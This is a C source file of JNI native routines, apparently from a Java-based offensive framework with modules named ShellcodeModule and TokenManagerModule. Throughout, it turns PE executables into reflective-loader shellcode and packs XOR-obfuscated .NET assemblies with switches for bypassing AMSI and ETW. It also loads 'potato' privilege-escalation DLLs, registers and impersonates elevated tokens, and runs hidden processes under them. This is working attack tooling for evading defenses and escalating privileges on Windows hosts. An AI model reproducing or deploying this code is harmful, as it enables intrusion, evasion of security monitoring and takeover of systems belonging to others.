/* PE -> shellcode (GSL5 PeLoader compatible: refldump-style stub + reloc)   */
/* ------------------------------------------------------------------------- */
static unsigned int pe_u32(const unsigned char *p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) | ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}
static void pe_put_u32(unsigned char *p, unsigned int v) {
    p[0] = (unsigned char)(v & 0xff);
    p[1] = (unsigned char)((v >> 8) & 0xff);
    p[2] = (unsigned char)((v >> 16) & 0xff);
    p[3] = (unsigned char)((v >> 24) & 0xff);
}

/*
 * Convert a PE (x86 or x64) into a self-contained shellcode blob:
 *   [in-memory image][extra append data][stub32/64][redirector at offset 0]
 * Returns 1 on success: *out_sc (malloc'd) / *out_len / *out_image_size.
 */
static int pe_to_shellcode_buf(const unsigned char *pe, size_t pe_len,
                               const unsigned char *append, size_t append_len,
                               const unsigned char *stub64, size_t stub64_len,
                               const unsigned char *stub32, size_t stub32_len,
                               unsigned char **out_sc, size_t *out_len,
                               size_t *out_image_size, char *log, size_t logcap,
                               char *err, size_t errcap) {
    unsigned int lfanew, opt, magic, size_of_image, size_of_headers, sect_align, subsys;
    unsigned short nsec, optsize, machine;
    int pe64, i, dd;
    int reloc_rva = 0, com_rva = 0, tls_rva = 0;
    unsigned char *img = NULL, *out = NULL;
    size_t total, stub_len;
    const unsigned char *stub;
    static const unsigned char redir_prefix[] = {
        0x4D, 0x5A, 0x45, 0x52, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x5B, 0x48, 0x83, 0xEB, 0x09,
        0x53, 0x48, 0x81, 0xC3
    };
    static const unsigned char redir_tail[] = {0xFF, 0xD3, 0xC3};

    memset(err, 0, errcap);
    if (log && logcap) log[0] = 0;
    if (pe_len < 64 || pe[0] != 'M' || pe[1] != 'Z') {
        snprintf(err, errcap, "not a PE file (bad MZ)");
        return 0;
    }
    lfanew = pe_u32(pe + 0x3c);
    if ((size_t)lfanew + 24 > pe_len || memcmp(pe + lfanew, "PE\0\0", 4) != 0) {
        snprintf(err, errcap, "bad PE signature");
        return 0;
    }
    machine = (unsigned short)(pe[lfanew + 4] | (pe[lfanew + 5] << 8));
    nsec = (unsigned short)(pe[lfanew + 6] | (pe[lfanew + 7] << 8));
    optsize = (unsigned short)(pe[lfanew + 20] | (pe[lfanew + 21] << 8));
    opt = lfanew + 24;
    if ((size_t)opt + optsize > pe_len) {
        snprintf(err, errcap, "optional header out of range");
        return 0;
    }
    magic = (unsigned short)(pe[opt] | (pe[opt + 1] << 8));
    if (magic == 0x20b) {
        pe64 = 1;
        dd = (int)opt + 112;
    } else if (magic == 0x10b) {
        pe64 = 0;
        dd = (int)opt + 96;
    } else {
        snprintf(err, errcap, "unsupported optional header magic 0x%x", magic);
        return 0;
    }
    if ((machine == 0x8664) != pe64) {
        snprintf(err, errcap, "machine/optional-header mismatch");
        return 0;
    }
    if ((size_t)dd + 16 * 8 > (size_t)opt + optsize) {
        snprintf(err, errcap, "data directories out of range");
        return 0;
    }
    reloc_rva = (int)pe_u32(pe + dd + 5 * 8);
    tls_rva = (int)pe_u32(pe + dd + 9 * 8);
    com_rva = (int)pe_u32(pe + dd + 14 * 8);
    if (reloc_rva == 0) {
        snprintf(err, errcap, "The PE must have relocations!");
        return 0;
    }
    if (com_rva != 0) {
        snprintf(err, errcap, ".NET applications are not supported (use dotnet mode)");
        return 0;
    }
    if (tls_rva != 0 && log && logcap) {
        strncat(log, "[WARNING] This application has TLS callbacks, which are not supported!\n",
                logcap - strlen(log) - 1);
    }
    size_of_image = pe_u32(pe + opt + 56);
    size_of_headers = pe_u32(pe + opt + 60);
    sect_align = pe_u32(pe + opt + 32);
    subsys = (unsigned int)(pe[opt + 68] | (pe[opt + 69] << 8));
    if (subsys != 2 && log && logcap) {
        strncat(log, "[WARNING] This is a console application! The recommended subsystem is GUI.\n",
                logcap - strlen(log) - 1);
    }
    if (size_of_image == 0 || size_of_image > 512u * 1024u * 1024u) {
        snprintf(err, errcap, "invalid SizeOfImage");
        return 0;
    }
    if (log && logcap) {
        char line[64];
        snprintf(line, sizeof(line), "[*] This is a x%d exe\n", pe64 ? 64 : 32);
        strncat(log, line, logcap - strlen(log) - 1);
    }
    stub = pe64 ? stub64 : stub32;
    stub_len = pe64 ? stub64_len : stub32_len;
    if (!stub || stub_len == 0) {
        snprintf(err, errcap, "missing stub%d.bin", pe64 ? 64 : 32);
        return 0;
    }
    img = (unsigned char *)calloc(1, size_of_image);
    if (!img) {
        snprintf(err, errcap, "out of memory");
        return 0;
    }
    for (i = 0; i < (int)nsec; i++) {
        size_t sh = (size_t)opt + optsize + (size_t)i * 40;
        unsigned int vsize, vaddr, rsize, raddr;
        if (sh + 40 > pe_len) break;
        vsize = pe_u32(pe + sh + 8);
        vaddr = pe_u32(pe + sh + 12);
        rsize = pe_u32(pe + sh + 16);
        raddr = pe_u32(pe + sh + 20);
        if (vaddr < size_of_image && rsize > 0 && raddr < pe_len) {
            unsigned int avail = (unsigned int)(pe_len - raddr);
            unsigned int copy = rsize < avail ? rsize : avail;
            if (vaddr + copy > size_of_image) copy = size_of_image - vaddr;
            memcpy(img + vaddr, pe + raddr, copy);
        }
    }
    if (size_of_headers > 0) {
        size_t h = size_of_headers < pe_len ? size_of_headers : pe_len;
        if (h > size_of_image) h = size_of_image;
        memcpy(img, pe, h);
    }
    total = (size_t)size_of_image + append_len;
    out = (unsigned char *)calloc(1, total + stub_len);
    if (!out) {
        free(img);
        snprintf(err, errcap, "out of memory");
        return 0;
    }
    memcpy(out, img, size_of_image);
    if (append_len > 0 && append) memcpy(out + size_of_image, append, append_len);
    memcpy(out + total, stub, stub_len);
    memcpy(out, redir_prefix, sizeof(redir_prefix));
    pe_put_u32(out + sizeof(redir_prefix), (unsigned int)total);
    memcpy(out + sizeof(redir_prefix) + 4, redir_tail, sizeof(redir_tail));
    for (i = 0; i < (int)nsec; i++) {
        size_t sh = (size_t)opt + optsize + (size_t)i * 40;
        unsigned int vsize, vaddr, vs;
        if (sh + 40 > pe_len) break;
        vsize = pe_u32(pe + sh + 8);
        vaddr = pe_u32(pe + sh + 12);
        vs = sect_align ? ((vsize + sect_align - 1) / sect_align) * sect_align : vsize;
        if (vaddr + vs > size_of_image) vs = vsize;
        pe_put_u32(out + sh + 8, vs);
        pe_put_u32(out + sh + 12, vaddr);
        pe_put_u32(out + sh + 16, vs);
        pe_put_u32(out + sh + 20, vaddr);
    }
    free(img);
    *out_sc = out;
    *out_len = total + stub_len;
    *out_image_size = (size_t)size_of_image;
    return 1;
}

static jobjectArray sc_conv_result(JNIEnv *env, int ok, const unsigned char *sc, size_t sc_len,
                                   const char *log, const char *err) {
    jclass obj_cls = (*env)->FindClass(env, "java/lang/Object");
    jclass bool_cls = (*env)->FindClass(env, "java/lang/Boolean");
    jmethodID bool_ctor = (*env)->GetMethodID(env, bool_cls, "<init>", "(Z)V");
    jobjectArray ret = (*env)->NewObjectArray(env, 4, obj_cls, NULL);
    jstring jlog = (*env)->NewStringUTF(env, log ? log : "");
    jstring jerr = (*env)->NewStringUTF(env, err ? err : "");
    (*env)->SetObjectArrayElement(env, ret, 0, (*env)->NewObject(env, bool_cls, bool_ctor, ok ? JNI_TRUE : JNI_FALSE));
    if (ok && sc && sc_len > 0) {
        jbyteArray jsc = (*env)->NewByteArray(env, (jsize)sc_len);
        (*env)->SetByteArrayRegion(env, jsc, 0, (jsize)sc_len, (const jbyte *)sc);
        (*env)->SetObjectArrayElement(env, ret, 1, jsc);
    }
    (*env)->SetObjectArrayElement(env, ret, 2, jlog);
    (*env)->SetObjectArrayElement(env, ret, 3, jerr);
    return ret;
}

/*
 * Java_zq7kx_modules_ShellcodeModule_peToShellcodeNative(byte[] pe, byte[] stub64,
 *     byte[] stub32, byte[] append) -> { ok, shellcodeBytes, logText, err }
 */
JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_ShellcodeModule_peToShellcodeNative(
    JNIEnv *env, jclass cls, jbyteArray pe_arr, jbyteArray stub64_arr,
    jbyteArray stub32_arr, jbyteArray append_arr) {
    jsize pe_len, s64_len = 0, s32_len = 0, ap_len = 0;
    unsigned char *pe = NULL, *s64 = NULL, *s32 = NULL, *ap = NULL;
    unsigned char *sc = NULL;
    size_t sc_len = 0, img_size = 0;
    char log[4096], err[512];
    int ok;
    jobjectArray ret;
    (void)cls;
    memset(log, 0, sizeof(log));
    memset(err, 0, sizeof(err));
    if (!pe_arr) return sc_conv_result(env, 0, NULL, 0, log, "pe bytes required");
    pe_len = (*env)->GetArrayLength(env, pe_arr);
    pe = (unsigned char *)malloc((size_t)(pe_len > 0 ? pe_len : 1));
    if (!pe) return sc_conv_result(env, 0, NULL, 0, log, "out of memory");
    (*env)->GetByteArrayRegion(env, pe_arr, 0, pe_len, (jbyte *)pe);
    s64_len = stub64_arr ? (*env)->GetArrayLength(env, stub64_arr) : 0;
    s32_len = stub32_arr ? (*env)->GetArrayLength(env, stub32_arr) : 0;
    ap_len = append_arr ? (*env)->GetArrayLength(env, append_arr) : 0;
    if (s64_len > 0) {
        s64 = (unsigned char *)malloc((size_t)s64_len);
        if (s64) (*env)->GetByteArrayRegion(env, stub64_arr, 0, s64_len, (jbyte *)s64);
    }
    if (s32_len > 0) {
        s32 = (unsigned char *)malloc((size_t)s32_len);
        if (s32) (*env)->GetByteArrayRegion(env, stub32_arr, 0, s32_len, (jbyte *)s32);
    }
    if (ap_len > 0) {
        ap = (unsigned char *)malloc((size_t)ap_len);
        if (ap) (*env)->GetByteArrayRegion(env, append_arr, 0, ap_len, (jbyte *)ap);
    }
    ok = pe_to_shellcode_buf(pe, (size_t)pe_len, ap, (size_t)ap_len,
                             s64, (size_t)s64_len, s32, (size_t)s32_len,
                             &sc, &sc_len, &img_size, log, sizeof(log), err, sizeof(err));
    ret = sc_conv_result(env, ok, sc, sc_len, log, err);
    free(sc);
    free(pe);
    free(s64);
    free(s32);
    free(ap);
    return ret;
}

/*
 * Java_zq7kx_modules_ShellcodeModule_dotnetToShellcodeNative(byte[] netPe, byte[] key,
 *     String commandLine, boolean is64, boolean bypassEtw, boolean bypassAmsi,
 *     byte[] stub64, byte[] stub32, byte[] invoke64, byte[] invoke32)
 * -> { ok, shellcodeBytes, logText, err }
 */
JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_ShellcodeModule_dotnetToShellcodeNative(
    JNIEnv *env, jclass cls, jbyteArray net_arr, jbyteArray key_arr, jstring cmd_line,
    jboolean is64, jboolean bypass_etw, jboolean bypass_amsi, jbyteArray stub64_arr,
    jbyteArray stub32_arr, jbyteArray inv64_arr, jbyteArray inv32_arr) {
    jsize net_len, key_len = 0, s64_len = 0, s32_len = 0, i64_len = 0, i32_len = 0;
    unsigned char *net = NULL, *key = NULL, *s64 = NULL, *s32 = NULL, *i64 = NULL, *i32 = NULL;
    unsigned char *sc = NULL, *info = NULL, *tmpl = NULL, *cmd_bytes = NULL;
    size_t sc_len = 0, img_size = 0, mark_off = 0, info_len, cmd_bytes_len = 0;
    char log[4096], err[512];
    static const char mark[] = "fuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuckfuck";
    const size_t mark_len = 120;
    int ok = 0;
    size_t i;
    jobjectArray ret = NULL;
    WCHAR *cmd_wide = NULL;
    (void)cls;

    memset(log, 0, sizeof(log));
    memset(err, 0, sizeof(err));
    if (!net_arr) return sc_conv_result(env, 0, NULL, 0, log, "assembly bytes required");
    net_len = (*env)->GetArrayLength(env, net_arr);
    net = (unsigned char *)malloc((size_t)(net_len > 0 ? net_len : 1));
    if (!net) return sc_conv_result(env, 0, NULL, 0, log, "out of memory");
    (*env)->GetByteArrayRegion(env, net_arr, 0, net_len, (jbyte *)net);
    if (key_arr) {
        key_len = (*env)->GetArrayLength(env, key_arr);
        if (key_len > 0) {
            key = (unsigned char *)malloc((size_t)key_len);
            if (key) (*env)->GetByteArrayRegion(env, key_arr, 0, key_len, (jbyte *)key);
        }
    }
    if (cmd_line) {
        jsize ulen = (*env)->GetStringLength(env, cmd_line);
        const jchar *u = (*env)->GetStringChars(env, cmd_line, NULL);
        if (u) {
            cmd_wide = (WCHAR *)malloc(((size_t)ulen + 8) * sizeof(WCHAR));
            if (cmd_wide) {
                cmd_wide[0] = 'r';
                cmd_wide[1] = 'u';
                cmd_wide[2] = 'n';
                cmd_wide[3] = ' ';
                if (ulen > 0) memcpy(cmd_wide + 4, u, (size_t)ulen * sizeof(WCHAR));
                cmd_wide[ulen + 4] = 0;
                if (ulen > 0) {
                    cmd_bytes_len = (size_t)(ulen + 4) * 2;
                    cmd_bytes = (unsigned char *)malloc(cmd_bytes_len);
                    if (cmd_bytes) memcpy(cmd_bytes, cmd_wide, cmd_bytes_len);
                }
            }
            (*env)->ReleaseStringChars(env, cmd_line, u);
        }
    }
    /* xor the command bytes and the assembly with the key */
    if (cmd_bytes && key && key_len > 0) {
        for (i = 0; i < cmd_bytes_len; i++) cmd_bytes[i] ^= key[i % (size_t)key_len];
    }
    if (key && key_len > 0) {
        for (i = 0; i < (size_t)net_len; i++) net[i] ^= key[i % (size_t)key_len];
    }
    info_len = (size_t)net_len + cmd_bytes_len + 2;
    info = (unsigned char *)calloc(1, info_len > mark_len ? info_len : mark_len);
    if (!info) {
        snprintf(err, sizeof(err), "out of memory");
        goto cleanup;
    }
    memcpy(info, net, (size_t)net_len);
    if (cmd_bytes && cmd_bytes_len > 0) memcpy(info + net_len, cmd_bytes, cmd_bytes_len);

    s64_len = stub64_arr ? (*env)->GetArrayLength(env, stub64_arr) : 0;
    s32_len = stub32_arr ? (*env)->GetArrayLength(env, stub32_arr) : 0;
    i64_len = inv64_arr ? (*env)->GetArrayLength(env, inv64_arr) : 0;
    i32_len = inv32_arr ? (*env)->GetArrayLength(env, inv32_arr) : 0;
    if (s64_len > 0) { s64 = (unsigned char *)malloc((size_t)s64_len); if (s64) (*env)->GetByteArrayRegion(env, stub64_arr, 0, s64_len, (jbyte *)s64); }
    if (s32_len > 0) { s32 = (unsigned char *)malloc((size_t)s32_len); if (s32) (*env)->GetByteArrayRegion(env, stub32_arr, 0, s32_len, (jbyte *)s32); }
    if (i64_len > 0) { i64 = (unsigned char *)malloc((size_t)i64_len); if (i64) (*env)->GetByteArrayRegion(env, inv64_arr, 0, i64_len, (jbyte *)i64); }
    if (i32_len > 0) { i32 = (unsigned char *)malloc((size_t)i32_len); if (i32) (*env)->GetByteArrayRegion(env, inv32_arr, 0, i32_len, (jbyte *)i32); }
    if (is64) {
        if (!i64 || i64_len == 0) { snprintf(err, sizeof(err), "missing InvokeAssembly-64.exe"); goto cleanup; }
        tmpl = i64;
    } else {
        if (!i32 || i32_len == 0) { snprintf(err, sizeof(err), "missing InvokeAssembly-32.exe"); goto cleanup; }
        tmpl = i32;
    }
    ok = pe_to_shellcode_buf(tmpl, (size_t)(is64 ? i64_len : i32_len), info, info_len,
                             s64, (size_t)s64_len, s32, (size_t)s32_len,
                             &sc, &sc_len, &img_size, log, sizeof(log), err, sizeof(err));
    if (!ok) goto cleanup;
    for (i = 0; i + mark_len <= sc_len; i++) {
        if (memcmp(sc + i, mark, mark_len) == 0) {
            mark_off = i;
            break;
        }
    }
    if (i + mark_len > sc_len || mark_off == 0) {
        snprintf(err, sizeof(err), "marker not found in InvokeAssembly");
        ok = 0;
        goto cleanup;
    }
    {
        unsigned char *patch = sc + mark_off;
        memset(patch, 0, mark_len);
        pe_put_u32(patch + 0, (unsigned int)net_len);
        pe_put_u32(patch + 4, (unsigned int)key_len);
        pe_put_u32(patch + 8, (unsigned int)(img_size - mark_off));
        pe_put_u32(patch + 12, (unsigned int)cmd_bytes_len);
        pe_put_u32(patch + 16, bypass_etw ? 1u : 0u);
        pe_put_u32(patch + 20, bypass_amsi ? 1u : 0u);
        if (key && key_len > 0 && (size_t)key_len <= mark_len - 24) {
            memcpy(patch + 24, key, (size_t)key_len);
        }
    }
    goto cleanup;

cleanup:
    ret = sc_conv_result(env, ok, ok ? sc : NULL, ok ? sc_len : 0, log, err);
    free(sc);
    free(info);
    free(net);
    if (key) {
        memset(key, 0, (size_t)key_len);
        free(key);
    }
    free(cmd_bytes);
    free(cmd_wide);
    free(s64);
    free(s32);
    free(i64);
    free(i32);
    return ret;
}


/* ------------------------------------------------------------------------- */
/* TokenManagerModule JNI: cached glutton potato DLLs + token context         */
/* ------------------------------------------------------------------------- */
typedef struct { uint64_t hash; uint64_t base; } tm_dll_cache_entry;
static tm_dll_cache_entry g_tm_dlls[8];
static int g_tm_dll_count = 0;

static uint64_t tm_fnv1a(const unsigned char *p, size_t n) {
    uint64_t h = 1469598103934665603ULL;
    size_t i;
    for (i = 0; i < n; i++) {
        h ^= (uint64_t)p[i];
        h *= 1099511628211ULL;
    }
    return h;
}

static uint64_t tm_map_dll_cached(const unsigned char *buf, size_t len, char *err, size_t errcap) {
    uint64_t h = tm_fnv1a(buf, len);
    uint64_t base = 0;
    int i;
    for (i = 0; i < g_tm_dll_count; i++) {
        if (g_tm_dlls[i].hash == h) return g_tm_dlls[i].base;
    }
    if (!load_pe64(buf, len, &base, err, errcap, NULL)) return 0;
    {
        const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)(uintptr_t)base;
        const IMAGE_NT_HEADERS64 *nt =
            (const IMAGE_NT_HEADERS64 *)(uintptr_t)(base + dos->e_lfanew);
        if (nt->OptionalHeader.AddressOfEntryPoint) {
            typedef BOOL(WINAPI * dllmain_fn)(HINSTANCE, DWORD, LPVOID);
            static unsigned char tm_reserved[64];
            dllmain_fn dm = (dllmain_fn)(uintptr_t)(base + nt->OptionalHeader.AddressOfEntryPoint);
            if (!dm((HINSTANCE)(uintptr_t)base, DLL_PROCESS_ATTACH, (LPVOID)tm_reserved)) {
                set_err(err, errcap, "DllMain returned FALSE");
                return 0;
            }
        }
    }
    if (g_tm_dll_count < 8) {
        g_tm_dlls[g_tm_dll_count].hash = h;
        g_tm_dlls[g_tm_dll_count].base = base;
        g_tm_dll_count++;
    }
    return base;
}

JNIEXPORT jstring JNICALL Java_zq7kx_modules_TokenManagerModule_callDllRunNative(
    JNIEnv *env, jclass cls, jstring dll_path, jstring json_args) {
    const char *path = NULL;
    const char *argstr = NULL;
    WCHAR *wpath = NULL;
    HMODULE h = NULL;
    const char *rv = NULL;
    char err[512];
    (void)cls;
    err[0] = 0;
    if (dll_path) path = (*env)->GetStringUTFChars(env, dll_path, NULL);
    if (!path || !path[0]) {
        if (path) (*env)->ReleaseStringUTFChars(env, dll_path, path);
        return (*env)->NewStringUTF(env, "dll path is empty");
    }
    wpath = sc_utf8_to_wide(path);
    (*env)->ReleaseStringUTFChars(env, dll_path, path);
    if (!wpath) return (*env)->NewStringUTF(env, "invalid dll path");
    h = LoadLibraryW(wpath);
    free(wpath);
    if (!h) {
        snprintf(err, sizeof(err), "LoadLibrary failed: %lu", (unsigned long)GetLastError());
    } else {
        typedef const char *(*run_fn)(const char *);
        run_fn fn = (run_fn)(void *)GetProcAddress(h, "Run");
        if (!fn) {
            snprintf(err, sizeof(err), "export not found: Run");
        } else {
            if (json_args) argstr = (*env)->GetStringUTFChars(env, json_args, NULL);
            rv = fn(argstr ? argstr : "{}");
            if (argstr) (*env)->ReleaseStringUTFChars(env, json_args, argstr);
            /* glutton potato DLLs may leave the caller thread impersonating a helper token;
             * drop any thread token so later module calls use our explicit context only. */
            RevertToSelf();
        }
    }
    if (!rv) rv = err;
    return (*env)->NewStringUTF(env, rv);
}

JNIEXPORT jboolean JNICALL Java_zq7kx_modules_TokenManagerModule_registerTokenNative(
    JNIEnv *env, jclass cls, jstring handle_str, jstring context_id) {
    const char *s;
    const char *c = NULL;
    unsigned long long v = 0;
    (void)cls;
    if (!handle_str) return JNI_FALSE;
    s = (*env)->GetStringUTFChars(env, handle_str, NULL);
    if (s) {
        const char *p = s;
        while (*p == ' ' || *p == '"' || *p == '\'') p++;
        if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) {
            v = _strtoui64(p + 2, NULL, 16);
        } else {
            v = _strtoui64(p, NULL, 16);
        }
        (*env)->ReleaseStringUTFChars(env, handle_str, s);
    }
    if (!v) return JNI_FALSE;
    if (context_id) {
        c = (*env)->GetStringUTFChars(env, context_id, NULL);
        if (c) {
            strncpy(g_elev_ctx_id, c, sizeof(g_elev_ctx_id) - 1);
            g_elev_ctx_id[sizeof(g_elev_ctx_id) - 1] = 0;
            (*env)->ReleaseStringUTFChars(env, context_id, c);
        }
    }
    tm_lock();
    g_elev_token = (HANDLE)(uintptr_t)v;
    tm_unlock();
    return JNI_TRUE;
}

JNIEXPORT jboolean JNICALL Java_zq7kx_modules_TokenManagerModule_impersonateNative(
    JNIEnv *env, jclass cls) {
    HANDLE h;
    (void)env;
    (void)cls;
    tm_lock();
    h = g_elev_token;
    tm_unlock();
    if (!h) return JNI_FALSE;
    return ImpersonateLoggedOnUser(h) ? JNI_TRUE : JNI_FALSE;
}

JNIEXPORT void JNICALL Java_zq7kx_modules_TokenManagerModule_revertNative(
    JNIEnv *env, jclass cls) {
    (void)env;
    (void)cls;
    RevertToSelf();
}

JNIEXPORT jboolean JNICALL Java_zq7kx_modules_TokenManagerModule_releaseTokenNative(
    JNIEnv *env, jclass cls) {
    (void)env;
    (void)cls;
    RevertToSelf();
    tm_lock();
    g_elev_token = NULL;
    g_elev_ctx_id[0] = 0;
    tm_unlock();
    return JNI_TRUE;
}

JNIEXPORT jboolean JNICALL Java_zq7kx_modules_TokenManagerModule_hasTokenNative(
    JNIEnv *env, jclass cls) {
    jboolean r;
    (void)env;
    (void)cls;
    tm_lock();
    r = g_elev_token ? JNI_TRUE : JNI_FALSE;
    tm_unlock();
    return r;
}

static void tm_append_quoted(WCHAR **pp, size_t *cap, size_t *len, const WCHAR *arg) {
    WCHAR *out = *pp;
    size_t n = *len;
    size_t need = wcslen(arg);
    size_t i;
    BOOL quote = (need == 0);
    for (i = 0; i < need; i++) {
        if (arg[i] == L' ' || arg[i] == L'\t' || arg[i] == L'"') quote = TRUE;
    }
    if (n > 0 && n + 2 < *cap) out[n++] = L' ';
    if (n + need * 2 + 8 >= *cap) {
        size_t ncap = (*cap) * 2 + need * 2 + 64;
        WCHAR *nb = (WCHAR *)realloc(out, ncap * sizeof(WCHAR));
        if (!nb) return;
        out = nb;
        *pp = out;
        *cap = ncap;
    }
    if (!quote) {
        memcpy(out + n, arg, need * sizeof(WCHAR));
        n += need;
    } else {
        size_t bs = 0;
        out[n++] = L'"';
        for (i = 0; i < need; i++) {
            WCHAR ch = arg[i];
            if (ch == L'\\') {
                bs++;
            } else if (ch == L'"') {
                size_t k;
                for (k = 0; k < bs * 2 + 1; k++) out[n++] = L'\\';
                out[n++] = L'"';
                bs = 0;
            } else {
                size_t k;
                for (k = 0; k < bs; k++) out[n++] = L'\\';
                bs = 0;
                out[n++] = ch;
            }
        }
        {
            size_t k;
            for (k = 0; k < bs * 2; k++) out[n++] = L'\\';
        }
        out[n++] = L'"';
    }
    out[n] = 0;
    *len = n;
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_TokenManagerModule_runArgvNative(
    JNIEnv *env, jclass cls, jobjectArray argv, jstring workdir, jint timeout_ms) {
    HANDLE tok = NULL;
    jsize argc;
    jsize i;
    WCHAR *cmdline = NULL;
    size_t cap = 4096;
    size_t len = 0;
    HANDLE hRead = NULL, hWrite = NULL;
    SECURITY_ATTRIBUTES sa;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    WCHAR *wd = NULL;
    const char *wd_utf8 = NULL;
    char err[512];
    unsigned char *out = NULL;
    size_t got = 0;
    DWORD exit_code = 0;
    BOOL created = FALSE;
    (void)cls;
    tm_lock();
    tok = g_elev_token;
    tm_unlock();
    if (!tok) return NULL;
    if (timeout_ms < 1000) timeout_ms = 1000;
    if (timeout_ms > 600000) timeout_ms = 600000;
    argc = argv ? (*env)->GetArrayLength(env, argv) : 0;
    if (argc <= 0) return NULL;
    cmdline = (WCHAR *)calloc(cap, sizeof(WCHAR));
    if (!cmdline) return NULL;
    for (i = 0; i < argc; i++) {
        jstring js = (jstring)(*env)->GetObjectArrayElement(env, argv, i);
        const char *u = js ? (*env)->GetStringUTFChars(env, js, NULL) : NULL;
        WCHAR *w = sc_utf8_to_wide(u ? u : "");
        if (u) (*env)->ReleaseStringUTFChars(env, js, u);
        if (js) (*env)->DeleteLocalRef(env, js);
        if (w) {
            tm_append_quoted(&cmdline, &cap, &len, w);
            free(w);
        }
    }
    if (!cmdline[0]) {
        free(cmdline);
        return NULL;
    }
    if (workdir) wd_utf8 = (*env)->GetStringUTFChars(env, workdir, NULL);
    if (wd_utf8 && wd_utf8[0]) wd = sc_utf8_to_wide(wd_utf8);
    memset(&sa, 0, sizeof(sa));
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    memset(err, 0, sizeof(err));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) {
        snprintf(err, sizeof(err), "CreatePipe failed: %lu", (unsigned long)GetLastError());
        goto done;
    }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    created = tm_create_process(cmdline, TRUE, CREATE_NO_WINDOW, &si, &pi, err, sizeof(err));
    if (hWrite) {
        CloseHandle(hWrite);
        hWrite = NULL;
    }
    if (!created) goto done;
    out = (unsigned char *)malloc(1024 * 1024);
    if (!out) {
        snprintf(err, sizeof(err), "out of memory");
        goto done;
    }
    got = sc_read_pipe(hRead, (int)timeout_ms, out, 1024 * 1024);
    if (WaitForSingleObject(pi.hProcess, 5000) == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        WaitForSingleObject(pi.hProcess, 500);
    }
    GetExitCodeProcess(pi.hProcess, &exit_code);

done:
    if (wd) free(wd);
    if (wd_utf8) (*env)->ReleaseStringUTFChars(env, workdir, wd_utf8);
    free(cmdline);
    if (!created) {
        if (out) free(out);
        if (hWrite) CloseHandle(hWrite);
        if (hRead) CloseHandle(hRead);
        if (err[0] == 0) snprintf(err, sizeof(err), "token process creation failed");
        {
            jbyteArray errb = (*env)->NewByteArray(env, (jsize)strlen(err));
            if (errb) (*env)->SetByteArrayRegion(env, errb, 0, (jsize)strlen(err), (const jbyte *)err);
            {
                jobjectArray ret = (*env)->NewObjectArray(env, 3, (*env)->FindClass(env, "java/lang/Object"), NULL);
                if (ret) {
                    (*env)->SetObjectArrayElement(env, ret, 0, (*env)->NewObject(env, (*env)->FindClass(env, "java/lang/Integer"), (*env)->GetMethodID(env, (*env)->FindClass(env, "java/lang/Integer"), "<init>", "(I)V"), (jint)-1));
                    (*env)->SetObjectArrayElement(env, ret, 1, (*env)->NewByteArray(env, 0));
                    jstring es = (*env)->NewStringUTF(env, err);
                    (*env)->SetObjectArrayElement(env, ret, 2, es);
                    return ret;
                }
            }
        }
        return NULL;
    }
    {
        jclass obj_cls = (*env)->FindClass(env, "java/lang/Object");
        jclass int_cls = (*env)->FindClass(env, "java/lang/Integer");
        jmethodID int_init = (*env)->GetMethodID(env, int_cls, "<init>", "(I)V");
        jobjectArray ret = (*env)->NewObjectArray(env, 3, obj_cls, NULL);
        jbyteArray bytes = (*env)->NewByteArray(env, (jsize)got);
        if (bytes && got > 0) (*env)->SetByteArrayRegion(env, bytes, 0, (jsize)got, (const jbyte *)out);
        (*env)->SetObjectArrayElement(env, ret, 0, (*env)->NewObject(env, int_cls, int_init, (jint)exit_code));
        (*env)->SetObjectArrayElement(env, ret, 1, bytes);
        (*env)->SetObjectArrayElement(env, ret, 2, NULL);
        if (out) free(out);
        if (hRead) CloseHandle(hRead);
        if (pi.hThread) CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
        return ret;
    }
}

JNIEXPORT jstring JNICALL Java_zq7kx_modules_TokenManagerModule_currentUserNative(
    JNIEnv *env, jclass cls) {
    HANDLE tok = NULL;
    char buf[512];
    (void)cls;
    buf[0] = 0;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &tok)) {
        OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok);
    }
    if (tok) {
        DWORD len = 0;
        GetTokenInformation(tok, TokenUser, NULL, 0, &len);
        if (len > 0) {
            TOKEN_USER *tu = (TOKEN_USER *)malloc(len);
            if (tu && GetTokenInformation(tok, TokenUser, tu, len, &len)) {
                WCHAR name[256];
                WCHAR dom[256];
                DWORD nl = 256, dl = 256;
                SID_NAME_USE use;
                if (LookupAccountSidW(NULL, tu->User.Sid, name, &nl, dom, &dl, &use)) {
                    WCHAR full[600];
                    _snwprintf(full, 600, L"%ls\%ls", dom, name);
                    full[599] = 0;
                    {
                        unsigned char *u = sc_wide_to_utf8(full, NULL);
                        if (u) {
                            strncpy(buf, (char *)u, sizeof(buf) - 1);
                            buf[sizeof(buf) - 1] = 0;
                            free(u);
                        }
                    }
                }
            }
            if (tu) free(tu);
        }
        CloseHandle(tok);
    }
    return (*env)->NewStringUTF(env, buf);
}
